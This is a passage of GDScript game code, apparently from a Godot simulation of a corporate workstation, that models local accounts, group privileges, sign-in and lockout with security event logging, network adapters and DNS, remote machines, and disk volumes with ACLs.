		{"name": "Remote Desktop Users", "description": "May sign in over Remote Desktop", "members": ["helpdesk"], "parents": ["Users"]},
		{"name": "Backup Operators", "description": "Back up and restore every file", "members": [], "parents": ["Users"]},
		{"name": "Guests", "description": "Restricted temporary access", "members": ["Guest"], "parents": []},
	]
	session_account = username

func account_by_name(account_name: String) -> Dictionary:
	for a in accounts:
		if String(a["name"]).to_lower() == account_name.strip_edges().to_lower():
			return a
	return {}

func group_by_name(group_name: String) -> Dictionary:
	for g in local_groups:
		if String(g["name"]) == group_name:
			return g
	return {}

func groups_for_account(account_name: String) -> Array:
	# Membership is transitive: a nested group passes its parents' rights down.
	var out: Array = []
	var seen: Dictionary = {}
	var queue: Array = []
	for g in local_groups:
		if (g["members"] as Array).has(account_name):
			queue.append(String(g["name"]))
	while not queue.is_empty():
		var group_name := String(queue.pop_front())
		if seen.has(group_name):
			continue
		seen[group_name] = true
		out.append(group_name)
		var group := group_by_name(group_name)
		for parent in group.get("parents", []):
			var key := String(parent)
			if not seen.has(key) and not group_by_name(key).is_empty():
				queue.append(key)
	return out

func accounts_in_group(group_name: String) -> Array:
	var g := group_by_name(group_name)
	if g.is_empty():
		return []
	return (g["members"] as Array).duplicate()

func account_privileges(account_name: String) -> Array:
	var out: Array = []
	for p in USER_PRIVILEGES:
		out.append(p)
	if groups_for_account(account_name).has("Administrators") or String(account_by_name(account_name).get("type", "")) == "Administrator":
		for p in ADMIN_PRIVILEGES:
			out.append(p)
	if groups_for_account(account_name).has("Backup Operators"):
		for p in ["SeBackupPrivilege", "SeRestorePrivilege"]:
			if not out.has(p):
				out.append(p)
	return out

func is_admin_account(account_name: String) -> bool:
	if account_name == "SYSTEM":
		return true
	return groups_for_account(account_name).has("Administrators") or String(account_by_name(account_name).get("type", "")) == "Administrator"

# --- Authentication, lockout and logon sessions --------------------------
# Credentials are not decoration: signing in as a standard account changes what
# every surface in this machine is allowed to do.
const DEFAULT_PASSWORD := "Vanta#2026"
const PASSWORD_EXPIRY_DAYS := 90
const LOGON_FAILURE_LIMIT := 5
const LOCKOUT_SECONDS := 180

var logon_sessions: Array = []
var logon_seq := 0
var last_auth_error := ""

func session_user() -> String:
	if session_account != "" and not account_by_name(session_account).is_empty():
		return String(account_by_name(session_account)["name"])
	return username

func session_account_full() -> String:
	return String(account_by_name(session_user()).get("full", user_name))

func session_session_entry() -> Dictionary:
	for raw in logon_sessions:
		var session: Dictionary = raw
		if String(session.get("account", "")) == session_user() and String(session.get("method", "")) == "Console":
			return session
	return {}

func password_expired(account_name: String) -> bool:
	var account := account_by_name(account_name)
	if account.is_empty():
		return false
	var expires := int(account.get("expires_days", 0))
	if expires <= 0:
		return false
	return int(account.get("password_age", 0)) >= expires

func password_days_left(account_name: String) -> int:
	var account := account_by_name(account_name)
	if account.is_empty():
		return 0
	var expires := int(account.get("expires_days", 0))
	if expires <= 0:
		return -1
	return maxi(expires - int(account.get("password_age", 0)), 0)

func account_locked(account_name: String) -> bool:
	var account := account_by_name(account_name)
	if account.is_empty():
		return false
	var until := int(account.get("locked_until", 0))
	if until <= 0:
		return false
	if until <= int(Time.get_unix_time_from_system()):
		account["locked_until"] = 0
		account["failed"] = 0
		return false
	return true

func lockout_remaining(account_name: String) -> int:
	var account := account_by_name(account_name)
	if account.is_empty():
		return 0
	return maxi(int(account.get("locked_until", 0)) - int(Time.get_unix_time_from_system()), 0)

func account_status(account_name: String) -> String:
	var account := account_by_name(account_name)
	if account.is_empty():
		return "Unknown"
	if account_locked(account_name):
		return "Locked out"
	if not bool(account.get("enabled", false)):
		return "Disabled"
	if password_expired(account_name):
		return "Password expired"
	if bool(account.get("must_change", false)):
		return "Must change password"
	return "Enabled"

# Every sign-in goes through here: the lock screen, the Users console and the
# remote desktop all share one credential store.
func attempt_logon(account_name: String, password: String, method: String = "Console", source: String = "") -> Dictionary:
	var clean := account_name.strip_edges()
	var account := account_by_name(clean)
	if account.is_empty():
		last_auth_error = "The user name or password is incorrect."
		log_event("Security", 4625, "Warning", machine_name, "An account failed to log on. Subject: " + clean + ", Logon type: 2.", true)
		return {"ok": false, "reason": last_auth_error, "account": clean}
	var name := String(account["name"])
	if account_locked(name):
		last_auth_error = "The account is locked out. An administrator must unlock it."
		return {"ok": false, "reason": last_auth_error, "account": name, "locked": true}
	if not bool(account["enabled"]):
		last_auth_error = "The account is disabled. Contact an administrator."
		log_event("Security", 4625, "Warning", machine_name, "An account failed to log on: " + name + " is disabled.", true)
		return {"ok": false, "reason": last_auth_error, "account": name}
	if password_expired(name):
		last_auth_error = "The password has expired and must be changed before signing in."
		return {"ok": false, "reason": last_auth_error, "account": name, "expired": true}
	if String(account.get("password", "")) != password:
		note_failed_account(name)
		account["failed"] = int(account.get("failed", 0)) + 1
		if int(account["failed"]) >= LOGON_FAILURE_LIMIT:
			account["locked_until"] = int(Time.get_unix_time_from_system()) + LOCKOUT_SECONDS
			account["failed"] = 0
			log_event("Security", 4740, "Warning", machine_name, "A user account was locked out: " + name + " after " + str(LOGON_FAILURE_LIMIT) + " failed sign-in attempts.", true)
			last_auth_error = "The account is now locked out."
		else:
			log_event("Security", 4625, "Warning", machine_name, "An account failed to log on. Subject: " + name + ", Logon type: 2.", true)
			last_auth_error = "The user name or password is incorrect."
		accounts_changed.emit()
		return {"ok": false, "reason": last_auth_error, "account": name}
	account["failed"] = 0
	account["locked_until"] = 0
	account["last"] = "Today " + sim_clock_text()
	logon_seq += 1
	var entry := {
		"id": logon_seq,
		"account": name,
		"method": method,
		"source": source if source != "" else machine_name,
		"started": sim_clock_text(),
	}
	logon_sessions.push_front(entry)
	while logon_sessions.size() > 24:
		logon_sessions.pop_back()
	log_event("Security", 4624, "Information", machine_name, "An account was successfully logged on. Account: " + name + ". Logon type: " + ("2 (interactive)" if method == "Console" else "10 (remote)") + ".", true)
	if is_admin_account(name):
		log_event("Security", 4672, "Information", machine_name, "Special privileges assigned to new logon. Account: " + name + ".", false)
	accounts_changed.emit()
	return {"ok": true, "reason": "Signed in as " + name + ".", "account": name, "session": entry}

# Switching the interactive session is a fresh logon, so privileges change with
# it and the old console session ends first.
func switch_account(account_name: String, password: String) -> Dictionary:
	var result := attempt_logon(account_name, password, "Console")
	if not bool(result.get("ok", false)):
		return result
	var previous := session_user()
	var kept: Array = []
	for raw in logon_sessions:
		var session: Dictionary = raw
		if String(session.get("method", "")) == "Console" and String(session.get("account", "")) == previous:
			continue
		kept.append(session)
	logon_sessions = kept
	session_account = String(result["account"])
	log_event("Security", 4634, "Information", machine_name, "An account was logged off: " + previous + ". The interactive session switched.", false)
	accounts_changed.emit()
	return result

func end_logon_session(id: int) -> bool:
	for i in range(logon_sessions.size()):
		var session: Dictionary = logon_sessions[i]
		if int(session.get("id", -1)) != id:
			continue
		logon_sessions.remove_at(i)
		log_event("Security", 4634, "Information", machine_name, "An account was logged off: " + String(session.get("account", "")) + " (" + String(session.get("method", "")) + ").", false)
		return true
	return false

func unlock_account(account_name: String) -> bool:
	var account := account_by_name(account_name)
	if account.is_empty():
		return false
	account["locked_until"] = 0
	account["failed"] = 0
	log_event("Security", 4767, "Information", machine_name, "A user account was unlocked: " + String(account["name"]) + ".", true)
	accounts_changed.emit()
	return true

func change_own_password(account_name: String, current: String, fresh: String) -> String:
	var account := account_by_name(account_name)
	if account.is_empty():
		return "That account does not exist."
	if String(account.get("password", "")) != current:
		last_auth_error = "The current password is incorrect."
		return last_auth_error
	if fresh.length() < 8:
		return "The password must be at least 8 characters."
	account["password"] = fresh
	account["password_age"] = 0
	account["must_change"] = false
	log_event("Security", 4723, "Information", machine_name, "An attempt was made to change an account's password: " + String(account["name"]) + ".", true)
	accounts_changed.emit()
	return "Password changed for " + String(account["name"]) + "."

func add_account(account_name: String, full_name: String, account_type: String) -> String:
	if not can("admin", "/"):
		return deny("admin", "/")
	var clean := account_name.strip_edges()
	if clean == "":
		return "An account needs a user name."
	if not account_by_name(clean).is_empty():
		return "An account named " + clean + " already exists."
	var kind := account_type if ACCOUNT_TYPES.has(account_type) else "Standard"
	accounts.append(_account_seed(clean, full_name.strip_edges() if full_name.strip_edges() != "" else clean, kind, true, "Created from Computer Management", "Never", 0))
	add_account_to_group(clean, "Users")
	if kind == "Administrator":
		add_account_to_group(clean, "Administrators")
	log_event("Security", 4720, "Information", machine_name, "A user account was created: " + clean + ".", true)
	accounts_changed.emit()
	return "Created account " + clean + ". Initial password: " + DEFAULT_PASSWORD

func remove_account(account_name: String) -> bool:
	if not can("admin", "/"):
		deny("admin", "/")
		return false
	var a := account_by_name(account_name)
	if a.is_empty() or String(a["name"]) == session_user():
		return false
	accounts.erase(a)
	for g in local_groups:
		(g["members"] as Array).erase(account_name)
	var kept: Array = []
	for raw in logon_sessions:
		if String((raw as Dictionary).get("account", "")) != account_name:
			kept.append(raw)
	logon_sessions = kept
	log_event("Security", 4726, "Warning", machine_name, "A user account was deleted: " + account_name + ".", true)
	accounts_changed.emit()
	return true

func set_account_enabled(account_name: String, enabled: bool) -> bool:
	if not can("admin", "/"):
		deny("admin", "/")
		return false
	var a := account_by_name(account_name)
	if a.is_empty():
		return false
	if String(a["name"]) == session_user() and not enabled:
		return false
	if bool(a["enabled"]) == enabled:
		return true
	a["enabled"] = enabled
	if enabled:
		a["locked_until"] = 0
		a["failed"] = 0
	else:
		var kept: Array = []
		for raw in logon_sessions:
			if String((raw as Dictionary).get("account", "")) != String(a["name"]):
				kept.append(raw)
		logon_sessions = kept
	log_event("Security", 4722 if enabled else 4725, "Information", machine_name, "A user account was " + ("enabled" if enabled else "disabled") + ": " + account_name + ".", true)
	accounts_changed.emit()
	_check_incident_events("account_changed", {"account": account_name, "enabled": enabled})
	return true

func set_account_type(account_name: String, account_type: String) -> bool:
	if not can("admin", "/"):
		deny("admin", "/")
		return false
	var a := account_by_name(account_name)
	if a.is_empty() or not ACCOUNT_TYPES.has(account_type):
		return false
	if String(a["name"]) == session_user() and account_type != "Administrator" and accounts_in_group("Administrators").size() <= 1:
		return false
	a["type"] = account_type
	if account_type == "Administrator":
		add_account_to_group(account_name, "Administrators")
	else:
		remove_account_from_group(account_name, "Administrators")
	log_event("Security", 4732, "Warning", machine_name, "" + account_name + " was changed to a " + account_type.to_lower() + " account.", true)
	accounts_changed.emit()
	return true

func set_account_password(account_name: String, password: String) -> String:
	if not can("admin", "/"):
		return deny("admin", "/")
	var a := account_by_name(account_name)
	if a.is_empty():
		return "That account does not exist."
	if password.length() < 8:
		return "The password must be at least 8 characters."
	a["password"] = password
	a["password_age"] = 0
	a["must_change"] = true
	a["locked_until"] = 0
	a["failed"] = 0
	log_event("Security", 4724, "Information", machine_name, "An attempt was made to reset the password of " + String(a["name"]) + ".", true)
	accounts_changed.emit()
	return "Password reset for " + String(a["name"]) + ". The account must change it at next sign-in."

func add_account_to_group(account_name: String, group_name: String) -> bool:
	if not can("admin", "/"):
		deny("admin", "/")
		return false
	var g := group_by_name(group_name)
	if g.is_empty() or account_by_name(account_name).is_empty():
		return false
	var members: Array = g["members"]
	if members.has(account_name):
		return true
	members.append(account_name)
	log_event("Security", 4732, "Information", machine_name, account_name + " was added to the " + group_name + " group.", true)
	accounts_changed.emit()
	return true

func remove_account_from_group(account_name: String, group_name: String) -> bool:
	if not can("admin", "/"):
		deny("admin", "/")
		return false
	var g := group_by_name(group_name)
	if g.is_empty():
		return false
	var members: Array = g["members"]
	if not members.has(account_name):
		return false
	if String(account_by_name(account_name).get("name", "")) == session_user() and group_name == "Administrators" and accounts_in_group("Administrators").size() <= 1:
		return false
	members.erase(account_name)
	log_event("Security", 4733, "Warning", machine_name, account_name + " was removed from the " + group_name + " group.", true)
	accounts_changed.emit()
	return true

# --- Network interfaces, routing and connections -------------------------
var interfaces: Array = []
var routes: Array = []
var connections: Array = []
var dns_cache: Array = []
# Hosts a discovery run has found. The workstation's own range is known from
# the previous pass; a client range stays unknown until a scan reaches it.
var discovered_ips: Array = []

func _build_interfaces() -> void:
	if not interfaces.is_empty():
		return
	interfaces = [
		{"name": "Ethernet", "description": "Intel I219-V Gigabit", "type": "ethernet", "mac": "3c:52:82:1a:7f:04", "ip": local_ip, "mask": subnet_mask, "gateway": gateway, "dns": dns_servers, "speed": "1 Gbps", "dhcp": true, "enabled": true, "dhcp_server": "10.20.4.1"},
		{"name": "Wi-Fi", "description": "Intel Wi-Fi 6E AX211", "type": "wifi", "mac": "8c:c6:81:44:9b:2e", "ip": "", "mask": "", "gateway": "", "dns": "", "speed": "Disconnected", "dhcp": true, "enabled": false, "dhcp_server": ""},
		{"name": "VANTA VPN", "description": "VANTA Secure Tunnel Adapter", "type": "vpn", "mac": "00:ff:56:41:4e:54", "ip": "10.20.12.17", "mask": "255.255.255.0", "gateway": "10.20.12.1", "dns": dns_servers, "speed": "180 Mbps", "dhcp": false, "enabled": true, "dhcp_server": ""},
		{"name": "Loopback", "description": "Software loopback interface 1", "type": "loopback", "mac": "", "ip": "127.0.0.1", "mask": "255.0.0.0", "gateway": "", "dns": "", "speed": "1 Gbps", "dhcp": false, "enabled": true, "dhcp_server": ""},
	]
	routes = [
		{"destination": "0.0.0.0", "mask": "0.0.0.0", "gateway": gateway, "metric": 25, "interface": "Ethernet", "note": "Default route"},
		{"destination": "10.20.4.0", "mask": "255.255.255.0", "gateway": "On-link", "metric": 281, "interface": "Ethernet", "note": "Corporate LAN"},
		{"destination": "127.0.0.0", "mask": "255.0.0.0", "gateway": "On-link", "metric": 331, "interface": "Loopback", "note": "Loopback"},
		{"destination": "10.20.12.0", "mask": "255.255.255.0", "gateway": "On-link", "metric": 21, "interface": "VANTA VPN", "note": "VPN pool"},
		{"destination": "10.20.8.0", "mask": "255.255.255.0", "gateway": "10.20.4.1", "metric": 30, "interface": "Ethernet", "note": "Client DMZ via gateway"},
	]
	connections = [
		{"proto": "TCP", "local": local_ip + ":50234", "remote": "10.20.4.31:8080", "state": "Established", "pid": 4188, "process": "OUTLOOK.EXE"},
		{"proto": "TCP", "local": local_ip + ":50110", "remote": "10.20.4.10:88", "state": "Established", "pid": 720, "process": "svchost.exe"},
		{"proto": "TCP", "local": local_ip + ":50322", "remote": "10.20.4.12:445", "state": "Established", "pid": 816, "process": "explorer.exe"},
		{"proto": "UDP", "local": local_ip + ":51234", "remote": "10.20.0.10:53", "state": "Listening", "pid": 720, "process": "svchost.exe"},
		{"proto": "TCP", "local": local_ip + ":50777", "remote": "185.220.101.45:443", "state": "Blocked", "pid": 2964, "process": "VANTA-Sync.exe"},
		{"proto": "TCP", "local": "10.20.12.17:50988", "remote": "10.20.12.14:443", "state": "Established", "pid": 4652, "process": "vpncli.exe"},
		{"proto": "TCP", "local": local_ip + ":49", "remote": "0.0.0.0:0", "state": "Listening", "pid": 4, "process": "System"},
	]
	dns_cache = [
		{"name": "acme.example", "address": "10.20.8.10", "type": "A", "ttl": 292},
		{"name": "acme-app-01.vanta.local", "address": "10.20.4.31", "type": "A", "ttl": 1180},
		{"name": "dc-01.vanta.local", "address": "10.20.4.10", "type": "A", "ttl": 1180},
		{"name": "update-checker.example", "address": "185.220.101.45", "type": "A", "ttl": 41},
		{"name": "vanta.security", "address": "10.20.8.10", "type": "A", "ttl": 640},
	]

func interface_by_name(interface_name: String) -> Dictionary:
	for i in interfaces:
		if String(i["name"]) == interface_name:
			return i
	return {}

func active_interface() -> Dictionary:
	for i in interfaces:
		if String(i["type"]) == "ethernet" and bool(i["enabled"]):
			return i
	return {}

func set_interface_enabled(interface_name: String, enabled: bool) -> bool:
	var i := interface_by_name(interface_name)
	if i.is_empty():
		return false
	if String(i["type"]) == "loopback":
		return false
	if bool(i["enabled"]) == enabled:
		return true
	i["enabled"] = enabled
	if enabled and String(i["type"]) == "ethernet":
		i["ip"] = local_ip
		i["mask"] = subnet_mask
		i["gateway"] = gateway
		i["dns"] = dns_servers
		i["speed"] = "1 Gbps"
	elif not enabled and String(i["type"]) == "ethernet":
		i["ip"] = ""
		i["mask"] = ""
		i["gateway"] = ""
		i["dns"] = ""
		i["speed"] = "Disconnected"
	i["dhcp_server"] = "" if not enabled else ("10.20.4.1" if String(i["type"]) == "ethernet" else String(i.get("dhcp_server", "")))
	if String(i["type"]) == "ethernet":
		set_network(enabled)
	if String(i["type"]) == "vpn":
		set_vpn(enabled)
	log_event("System", 27, "Information", machine_name, "Network adapter " + interface_name + " is now " + ("enabled" if enabled else "disabled") + ".", true)
	network_changed.emit()
	return true

func connection_rows() -> Array:
	var out: Array = []
	for c in connections:
		if not network_connected and String(c["proto"]) == "TCP" and String(c["state"]) == "Established":
			continue
		out.append(c)
	return out

func ping_target(query: String) -> Dictionary:
	if not network_connected:
		return {"ok": false, "latency": 0, "text": "The network adapter is disconnected."}
	var target := query.strip_edges()
	if target == "":
		return {"ok": false, "latency": 0, "text": "Name or address required."}
	var h := resolve_host(target)
	if h.is_empty():
		log_event("Network", 1014, "Warning", machine_name, "Name resolution failed for " + target + ".", true)
		return {"ok": false, "latency": 0, "text": "Ping request could not find host " + target + "."}
	if not machine_online(String(h["ip"])):
		log_event("Network", 1014, "Warning", machine_name, "Echo request to " + String(h["ip"]) + " timed out.", true)
		return {"ok": false, "latency": 0, "text": "Request timed out (host is off)."}
	var latency := 1 + int(h["latency"])
	log_event("Network", 1014, "Information", machine_name, "Echo reply from " + String(h["ip"]) + ": time=" + str(latency) + "ms.")
	return {"ok": true, "latency": latency, "text": "Reply from " + String(h["ip"]) + ": time=" + str(latency) + "ms TTL=" + str(int(h["ttl"]))}

# --- Adapter configuration -----------------------------------------------
func valid_ipv4(text: String) -> bool:
	var parts := text.strip_edges().split(".", false)
	if parts.size() != 4:
		return false
	for part in parts:
		var piece := String(part)
		if not piece.is_valid_int():
			return false
		var value := int(piece)
		if value < 0 or value > 255:
			return false
	return true

func valid_mask(text: String) -> bool:
	return text in ["255.0.0.0", "255.255.0.0", "255.255.255.0", "255.255.255.128", "255.255.255.192"]

func valid_dns(text: String) -> bool:
	for part in text.split(",", false):
		if not valid_ipv4(String(part)):
			return false
	return text.strip_edges() != ""

# The active adapter is the machine's address: changing its configuration moves
# the routes, the DNS servers and everything that reports the local address.
func _sync_primary_interface() -> void:
	var ethernet := interface_by_name("Ethernet")
	if ethernet.is_empty() or String(ethernet.get("ip", "")) == "":
		return
	local_ip = String(ethernet["ip"])
	subnet_mask = String(ethernet["mask"])
	gateway = String(ethernet["gateway"])
	dns_servers = String(ethernet["dns"])
	for raw in routes:
		var route: Dictionary = raw
		match String(route.get("note", "")):
			"Default route":
				route["gateway"] = gateway
			"Corporate LAN":
				route["mask"] = subnet_mask

func set_interface_dhcp(interface_name: String, on: bool) -> String:
	if not can("admin", "/"):
		return deny("admin", "/")
	var iface := interface_by_name(interface_name)
	if iface.is_empty():
		return "That adapter does not exist."
	if String(iface["type"]) == "loopback":
		return "The loopback interface cannot be reconfigured."
	iface["dhcp"] = on
	if on:
		iface["dhcp_server"] = "10.20.4.1" if String(iface["type"]) == "ethernet" else "10.20.12.1"
		if String(iface["type"]) == "ethernet":
			iface["ip"] = "10.20.4.17"
			iface["mask"] = "255.255.255.0"
			iface["gateway"] = "10.20.4.1"
			iface["dns"] = "10.20.0.10, 10.20.0.11"
		_sync_primary_interface()
	else:
		iface["dhcp_server"] = ""
	log_event("Network", 4202, "Information", machine_name, "The IP address configuration of " + interface_name + " was changed. DHCP is now " + ("enabled" if on else "disabled") + ".", true)
	network_changed.emit()
	return ""

func set_interface_address(interface_name: String, ip: String, mask: String, address_gateway: String) -> String:
	if not can("admin", "/"):
		return deny("admin", "/")
	var iface := interface_by_name(interface_name)
	if iface.is_empty():
		return "That adapter does not exist."
	if String(iface["type"]) == "loopback":
		return "The loopback interface cannot be reconfigured."
	if not valid_ipv4(ip):
		return "The IP address must be four octets between 0 and 255."
	if not valid_mask(mask):
		return "That subnet mask is not supported."
	if address_gateway.strip_edges() != "" and not valid_ipv4(address_gateway):
		return "The default gateway must be a valid address, or blank."
	iface["dhcp"] = false
	iface["dhcp_server"] = ""
	iface["ip"] = ip.strip_edges()
	iface["mask"] = mask.strip_edges()
	iface["gateway"] = address_gateway.strip_edges()
	iface["speed"] = "1 Gbps"
	_sync_primary_interface()
	log_event("Network", 4200, "Information", machine_name, "The system IP address of " + interface_name + " changed to " + ip.strip_edges() + " / " + mask.strip_edges() + ".", true)
	network_changed.emit()
	return ""

func set_interface_dns(interface_name: String, dns: String) -> String:
	if not can("admin", "/"):
		return deny("admin", "/")
	var iface := interface_by_name(interface_name)
	if iface.is_empty():
		return "That adapter does not exist."
	if not valid_dns(dns):
		return "Enter one or more DNS servers separated by commas."
	iface["dns"] = dns.strip_edges()
	_sync_primary_interface()
	log_event("Network", 4202, "Information", machine_name, "DNS servers for " + interface_name + " changed to " + dns.strip_edges() + ".", true)
	network_changed.emit()
	return ""

func flush_dns() -> int:
	var cleared := dns_cache.size()
	dns_cache = []
	log_event("System", 1103, "Information", machine_name, "The DNS resolver cache was flushed (%d entries)." % cleared)
	network_changed.emit()
	return cleared

# --- Remote machines -----------------------------------------------------
# Each host keeps its own power, uptime and load, so a remote machine is a
# simulated computer rather than a row in a scan table.
var machine_overrides: Dictionary = {}
var remote_sessions: Array = []
var custom_hosts: Array = []

func _host_seed(ip: String) -> int:
	var total := 17
	for i in range(ip.length()):
		total = (total * 31 + ip.unicode_at(i)) % 9973
	return total

func machine_state(ip: String) -> Dictionary:
	var h := host_by_ip(ip)
	if h.is_empty():
		return {}
	var seed := _host_seed(ip)
	var override: Dictionary = {}
	var raw = machine_overrides.get(ip)
	if typeof(raw) == TYPE_DICTIONARY:
		override = raw
	var power := String(override.get("power", "On"))
	var online := power == "On"
	var users: Array = h["users"]
	var logged := String(users[0]) if not users.is_empty() else "SYSTEM"
	var protocol := ""
	if host_ip_has_port(ip, 3389) == "open":
		protocol = "RDP"
	elif host_ip_has_port(ip, 22) == "open":
		protocol = "SSH"
	return {
		"ip": ip,
		"hostname": String(h["hostname"]),
		"role": String(h["role"]),
		"os": String(h["os"]),
		"power": power,
		"online": online,
		"uptime": duration_text(float(600 + (seed % 52000) * 60)) if online else "—",
		"user": logged,
		"cpu": 0.0 if not online else float(5 + seed % 47),
		"ram": 0.0 if not online else float(22 + seed % 58),
		"disk": float(24 + seed % 61),
		"processes": 0 if not online else 38 + seed % 120,
		"services": 0 if not online else 42 + seed % 90,
		"patches": 100 - seed % 18,
		"protocol": protocol,
		"maintenance": String(override.get("maintenance", "")),
		"boot": String(override.get("boot", "2026-12-0" + str(1 + seed % 8) + " 06:" + "%02d" % (seed % 60))),
	}

func host_ip_has_port(ip: String, port: int) -> String:
	var h := host_by_ip(ip)
	for p in h.get("ports", []):
		if int((p as Dictionary).get("port", -1)) == port:
			return String((p as Dictionary).get("state", ""))
	return ""

func machine_online(ip: String) -> bool:
	var state := machine_state(ip)
	return not state.is_empty() and bool(state["online"])

func machines() -> Array:
	var out: Array = []
	for h in hosts:
		out.append(machine_state(String(h["ip"])))
	return out

func set_machine_power(ip: String, on: bool) -> bool:
	var state := machine_state(ip)
	if state.is_empty():
		return false
	if not machine_overrides.has(ip):
		machine_overrides[ip] = {}
	var entry: Dictionary = machine_overrides[ip]
	entry["power"] = "On" if on else "Off"
	machine_overrides[ip] = entry
	if not on:
		disconnect_machine(ip, true)
	log_event("System", 6005 if on else 6006, "Information", String(state["hostname"]), "The system " + ("started" if on else "shut down") + " (remote power control).", true)
	machines_changed.emit()
	return true

func connect_machine(ip: String) -> Dictionary:
	var state := machine_state(ip)
	if state.is_empty():
		return {"ok": false, "reason": "That address is not in the asset list."}
	if not bool(state["online"]):
		return {"ok": false, "reason": "The machine is powered off."}
	if remote_session_for(ip) != -1:
		return {"ok": true, "reason": "already connected", "protocol": String(state["protocol"])}
	var protocol := String(state["protocol"])
	if protocol == "":
		return {"ok": false, "reason": "No remote shell is exposed on this host."}
	remote_sessions.append({"ip": ip, "protocol": protocol, "user": String(state["user"]), "since": sim_clock_text()})
	log_event("Security", 4624, "Information", String(state["hostname"]), "An account was successfully logged on over " + protocol + ". Account: " + String(state["user"]) + ". Source: " + local_ip + ".", true)
	machines_changed.emit()
	return {"ok": true, "reason": "connected", "protocol": protocol}

func remote_session_for(ip: String) -> int:
	for i in range(remote_sessions.size()):
		if String((remote_sessions[i] as Dictionary).get("ip", "")) == ip:
			return i
	return -1

func disconnect_machine(ip: String, quiet: bool = false) -> bool:
	var at := remote_session_for(ip)
	if at < 0:
		return false
	remote_sessions.remove_at(at)
	if not quiet:
		var state := machine_state(ip)
		log_event("Security", 4634, "Information", String(state.get("hostname", ip)), "An account was logged off. Session ended from " + machine_name + ".")
	machines_changed.emit()
	return true

# --- Storage ------------------------------------------------------------
const ACL_LEVELS := ["Full control", "Modify", "Read & execute", "Read", "Write"]
var storage_disks: Array = []
var storage_volumes: Array = []
var acl_overrides: Dictionary = {}

func _build_storage() -> void:
	if not storage_disks.is_empty():
		return
	storage_disks = [
		{"disk": "Disk 0", "model": "Samsung PM9A1 NVMe", "bus": "NVMe", "size_gb": 953.9, "health": "Healthy", "temperature": 38, "partitions": [
			{"index": 1, "label": "EFI System", "size_gb": 0.5, "type": "EFI", "volume": ""},
			{"index": 2, "label": "OS", "size_gb": 476.9, "type": "NTFS", "volume": "C:"},
			{"index": 3, "label": "DATA", "size_gb": 477.0, "type": "NTFS", "volume": "D:"},
		]},
		{"disk": "Disk 1", "model": "VANTA Vault USB 3.2", "bus": "USB", "size_gb": 57.3, "health": "Warning", "temperature": 44, "partitions": [
			{"index": 1, "label": "EVIDENCE", "size_gb": 57.3, "type": "exFAT", "volume": "E:"},
		]},
		{"disk": "Disk 2", "model": "WD SN770 NVMe (spare bay)", "bus": "NVMe", "size_gb": 476.9, "health": "Healthy", "temperature": 34, "partitions": []},
	]
	storage_volumes = [
		{"id": "C:", "disk": "Disk 0", "label": "OS", "fs": "NTFS", "total_gb": 476.9, "base_used_gb": 212.4, "path": "/", "status": "Healthy", "boot": true, "partition": 2},
		{"id": "D:", "disk": "Disk 0", "label": "DATA", "fs": "NTFS", "total_gb": 477.0, "base_used_gb": 88.6, "path": "", "status": "Healthy", "boot": false, "partition": 3},
		{"id": "E:", "disk": "Disk 1", "label": "EVIDENCE", "fs": "exFAT", "total_gb": 57.3, "base_used_gb": 31.2, "path": "", "status": "Healthy", "boot": false, "partition": 1},
	]
	# Standard accounts may read the client folders but not change them, which
	# makes the ACL editor a live test rather than a display.
	acl_overrides = {
		"/Documents/Clients": [
			{"principal": "Users", "level": "Read", "allow": true, "inherited": false},
			{"principal": "helpdesk", "level": "Modify", "allow": true, "inherited": false},
		],
		"/Program Files": [
			{"principal": "Users", "level": "Read & execute", "allow": true, "inherited": false},
		],
	}

func _partition_unallocated(disk: Dictionary) -> float:
	var total := float(disk.get("size_gb", 0.0))
	for raw in disk.get("partitions", []):
		total -= float((raw as Dictionary).get("size_gb", 0.0))
	return maxf(total, 0.0)

func disk_unallocated(disk_name: String) -> float:
	var disk := disk_by_name(disk_name)
	if disk.is_empty():
		return 0.0
	return _partition_unallocated(disk)

func volume_letters() -> Array:
	var out: Array = []
	for volume in storage_volumes:
		out.append(String((volume as Dictionary)["id"]).trim_suffix(":"))
	return out

# Formatting free space is a real disk operation: a partition and a volume are
# created, the volume is mounted as a folder, and the layout on the disk changes.
func create_volume(disk_name: String, letter: String, label: String, size_gb: float) -> String:
	if not can("admin", "/"):
		return deny("admin", "/")
	var disk := disk_by_name(disk_name)
	if disk.is_empty():
		return "That disk does not exist."
	var clean := letter.strip_edges().trim_suffix(":").to_upper()
	var code := clean.unicode_at(0) if clean.length() == 1 else 0
	if clean.length() != 1 or code < 67 or code > 90:
		return "A volume letter between C and Z is required."
	if not volume_by_id(clean + ":").is_empty():
		return "Volume " + clean + ": is already in use."
	var free_space := _partition_unallocated(disk)
	var ask := clampf(size_gb, 1.0, free_space)
	if free_space < 1.0:
		return "There is no unallocated space on " + disk_name + "."
	if ask > free_space:
		return "Only %.1f GB is unallocated on %s." % [free_space, disk_name]
	var partitions: Array = disk.get("partitions", [])
	var next_index := 1
	for raw in partitions:
		next_index = maxi(next_index, int((raw as Dictionary).get("index", 0)) + 1)
	partitions.append({"index": next_index, "label": label.strip_edges() if label.strip_edges() != "" else clean, "size_gb": ask, "type": "NTFS", "volume": clean + ":"})
	disk["partitions"] = partitions
	storage_volumes.append({
		"id": clean + ":", "disk": disk_name,
		"label": label.strip_edges() if label.strip_edges() != "" else clean,
		"fs": "NTFS", "total_gb": ask, "base_used_gb": 0.4,
		"path": "/Volumes/" + clean, "status": "Healthy", "boot": false, "partition": next_index,
	})
	var volumes := resolve("/Volumes")
	if volumes.is_empty():
		_add_folder(_root, "Volumes")
		volumes = resolve("/Volumes")
	if not volumes.is_empty():
		_add_folder(volumes, clean)
		_repath(volumes)
	log_event("System", 98, "Information", machine_name, "A new volume " + clean + ": (" + disk_name + ", %.1f GB) was formatted and mounted at /Volumes/%s." % [ask, clean], true)
	storage_changed.emit()
	files_changed.emit("/")
	return ""

func volume_by_id(volume_id: String) -> Dictionary:
	for v in storage_volumes:
		if String(v["id"]) == volume_id:
			return v
	return {}

func disk_by_name(disk_name: String) -> Dictionary:
	for d in storage_disks:
		if String(d["disk"]) == disk_name:
			return d
	return {}

# Used space includes the live file system, so a download or a new folder moves
# the bar on the volume that holds it.
func volume_usage(volume: Dictionary) -> Dictionary:
	var total := float(volume.get("total_gb", 1.0))
	var used := float(volume.get("base_used_gb", 0.0))
	var path := String(volume.get("path", ""))
	if path != "":
		used += float(disk_usage_bytes(path)) / 1073741824.0
	used = clampf(used, 0.0, total - 0.4)
	return {"used": used, "free": total - used, "total": total, "percent": used / total * 100.0}

func storage_disks_view() -> Array:
	var out: Array = []
	for d in storage_disks:
